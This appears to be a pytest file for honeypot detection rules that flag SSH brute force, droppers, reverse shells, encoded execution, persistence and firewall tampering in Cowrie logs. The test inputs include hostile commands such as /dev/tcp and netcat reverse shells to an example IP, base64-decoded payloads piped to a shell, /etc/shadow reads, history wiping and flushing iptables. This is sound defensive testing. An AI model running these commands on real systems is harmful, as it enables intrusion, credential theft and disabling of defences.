from collections import defaultdict

import pytest

from detections.local_rules import RULES, _has_term, run_all, ssh_bruteforce
from detections.rules import load_rules

EXPECTED = {
    "bruteforce_only": {"01_ssh_bruteforce"},
    "bruteforce_success_recon": {"01_ssh_bruteforce", "04_success_after_bruteforce", "06_system_discovery"},
    "miner_dropper": {"02_download_command", "03_tmp_execution", "05_ssh_key_persistence", "07_cryptominer",
                      "09_clear_history", "10_cron_persistence"},
    "mirai_botnet": {"02_download_command", "03_tmp_execution", "08_busybox_probe"},
    "ssh_key_implant": {"05_ssh_key_persistence", "11_password_change"},
    "egress_check": {"02_download_command"},
    "prompt_injection_dropper": {"02_download_command", "03_tmp_execution", "09_clear_history"},
    "operator_validation": {"02_download_command", "03_tmp_execution"},
    "internal_vuln_scan": {"01_ssh_bruteforce"},
    "internal_lateral": {"01_ssh_bruteforce", "02_download_command", "03_tmp_execution", "04_success_after_bruteforce",
                         "12_credential_file_access"},
    "scanner_noise": set(),
    "mirai_telnet": {"01_ssh_bruteforce", "04_success_after_bruteforce", "02_download_command", "03_tmp_execution",
                     "08_busybox_probe"},
    "reverse_shell": {"13_reverse_shell"},
    "encoded_dropper": {"09_clear_history", "14_encoded_execution"},
    "defense_tampering": {"15_firewall_tampering"},
}


def test_every_kql_rule_has_metadata_and_a_python_mirror():
    rules = load_rules()
    assert set(rules) == set(RULES)
    for rule in rules.values():
        assert rule.severity in {"Informational", "Low", "Medium", "High"}
        assert all(t.startswith("T1") for t in rule.techniques)
        assert rule.frequency.startswith("PT") and rule.period.startswith("PT")
        assert rule.description


@pytest.fixture(scope="module")
def alerts(events):
    return run_all(events)


def test_rules_fire_per_scenario(sim, alerts):
    fired = defaultdict(set)
    for alert in alerts:
        fired[sim.truth[alert["src_ip"]].scenario].add(alert["rule_id"])
    for scenario, expected in EXPECTED.items():
        assert fired.get(scenario, set()) == expected, scenario


def test_alert_shape_and_unique_ids(alerts):
    assert len({a["alert_id"] for a in alerts}) == len(alerts)
    for alert in alerts:
        assert {"alert_id", "rule_id", "rule_name", "rule_severity", "techniques", "src_ip",
                "first_seen", "last_seen", "evidence"} <= alert.keys()
        assert alert["first_seen"] <= alert["last_seen"]


def _failures(n):
    return [{"eventid": "cowrie.login.failed", "src_ip": "203.0.113.9", "session": "s", "username": "root",
             "TimeGenerated": f"2026-09-01T10:0{i // 10}:{i % 10 * 5:02d}.000000Z"} for i in range(n)]


def test_bruteforce_threshold():
    assert ssh_bruteforce(_failures(20)) == []
    assert len(ssh_bruteforce(_failures(21))) == 1


def test_busybox_probe_is_case_sensitive():
    from detections.local_rules import busybox_probe

    def cmd(text):
        return [{"eventid": "cowrie.command.input", "src_ip": "203.0.113.9", "session": "s", "input": text,
                 "TimeGenerated": "2026-09-01T10:00:00.000000Z", "protocol": "telnet"}]

    assert busybox_probe(cmd("/bin/busybox ECCHI"))[0]["evidence"]["Probes"] == ["ECCHI"]
    assert busybox_probe(cmd("cat /proc/mounts; /bin/busybox QWERT; echo ok"))
    assert busybox_probe(cmd("/bin/busybox wget http://x/y")) == []  # a real applet
    assert busybox_probe(cmd("/bin/busybox ls")) == []


def test_has_term_matching():
    assert _has_term("cd /tmp; /usr/bin/wget http://x", "wget")
    assert not _has_term("echo wgetrc", "wget")


def test_clear_history_detection():
    from detections.local_rules import clear_history

    def cmd(text):
        return [{"eventid": "cowrie.command.input", "src_ip": "203.0.113.9", "session": "s", "input": text,
                 "TimeGenerated": "2026-09-01T10:00:00.000000Z"}]

    assert clear_history(cmd("history -c"))[0]["evidence"]["Commands"] == ["history -c"]
    assert clear_history(cmd("rm -f ~/.bash_history"))
    assert clear_history(cmd("unset HISTFILE && exit"))
    assert clear_history(cmd("history")) == []  # viewing history is not wiping it


def test_cron_persistence_detection():
    from detections.local_rules import cron_persistence

    def cmd(text):
        return [{"eventid": "cowrie.command.input", "src_ip": "203.0.113.9", "session": "s", "input": text,
                 "TimeGenerated": "2026-09-01T10:00:00.000000Z"}]

    assert cron_persistence(cmd("(crontab -l; echo '@reboot /tmp/x') | crontab -"))
    assert cron_persistence(cmd("crontab -e"))
    assert cron_persistence(cmd("echo '*/5 * * * * root /tmp/x' >> /etc/crontab"))
    assert cron_persistence(cmd("crontab -l")) == []  # listing is recon, not persistence


def test_password_change_detection():
    from detections.local_rules import password_change

    def cmd(text):
        return [{"eventid": "cowrie.command.input", "src_ip": "203.0.113.9", "session": "s", "input": text,
                 "TimeGenerated": "2026-09-01T10:00:00.000000Z"}]

    assert password_change(cmd("echo 'root:newpass' | chpasswd"))
    assert password_change(cmd("usermod -p 'hash' root"))
    assert password_change(cmd("cat /etc/passwd")) == []  # reading the passwd file is not a change


def test_credential_file_access_detection():
    from detections.local_rules import credential_file_access

    def cmd(text):
        return [{"eventid": "cowrie.command.input", "src_ip": "203.0.113.9", "session": "s", "input": text,
                 "TimeGenerated": "2026-09-01T10:00:00.000000Z"}]

    assert credential_file_access(cmd("cat /etc/shadow"))
    assert credential_file_access(cmd("grep root /etc/gshadow"))
    assert credential_file_access(cmd("cat /etc/passwd")) == []  # world-readable file, not the hashed one


def test_reverse_shell_detection():
    from detections.local_rules import reverse_shell

    def cmd(text):
        return [{"eventid": "cowrie.command.input", "src_ip": "203.0.113.9", "session": "s", "input": text,
                 "TimeGenerated": "2026-09-01T10:00:00.000000Z"}]

    assert reverse_shell(cmd("bash -i >& /dev/tcp/198.51.100.9/4444 0>&1"))
    assert reverse_shell(cmd("nc -e /bin/sh 198.51.100.9 4444"))
    assert reverse_shell(cmd("ls -la")) == []


def test_encoded_execution_detection():
    from detections.local_rules import encoded_execution

    def cmd(text):
        return [{"eventid": "cowrie.command.input", "src_ip": "203.0.113.9", "session": "s", "input": text,
                 "TimeGenerated": "2026-09-01T10:00:00.000000Z"}]

    assert encoded_execution(cmd("echo aWQ= | base64 -d | sh"))
    assert encoded_execution(cmd("echo aWQ= | base64 --decode | bash"))
    assert encoded_execution(cmd("openssl enc -d -aes-256-cbc -in /tmp/p"))
    assert encoded_execution(cmd("xxd -r -p /tmp/hex > /tmp/bin"))
    assert encoded_execution(cmd("base64 /etc/hostname")) == []  # encoding output is not decoding a payload


def test_firewall_tampering_detection():
    from detections.local_rules import firewall_tampering

    def cmd(text):
        return [{"eventid": "cowrie.command.input", "src_ip": "203.0.113.9", "session": "s", "input": text,
                 "TimeGenerated": "2026-09-01T10:00:00.000000Z"}]

    assert firewall_tampering(cmd("ufw disable"))
    assert firewall_tampering(cmd("iptables -F && setenforce 0"))
    assert firewall_tampering(cmd("systemctl stop firewalld"))
    assert firewall_tampering(cmd("iptables -L -n")) == []  # listing firewall rules is recon, not tampering
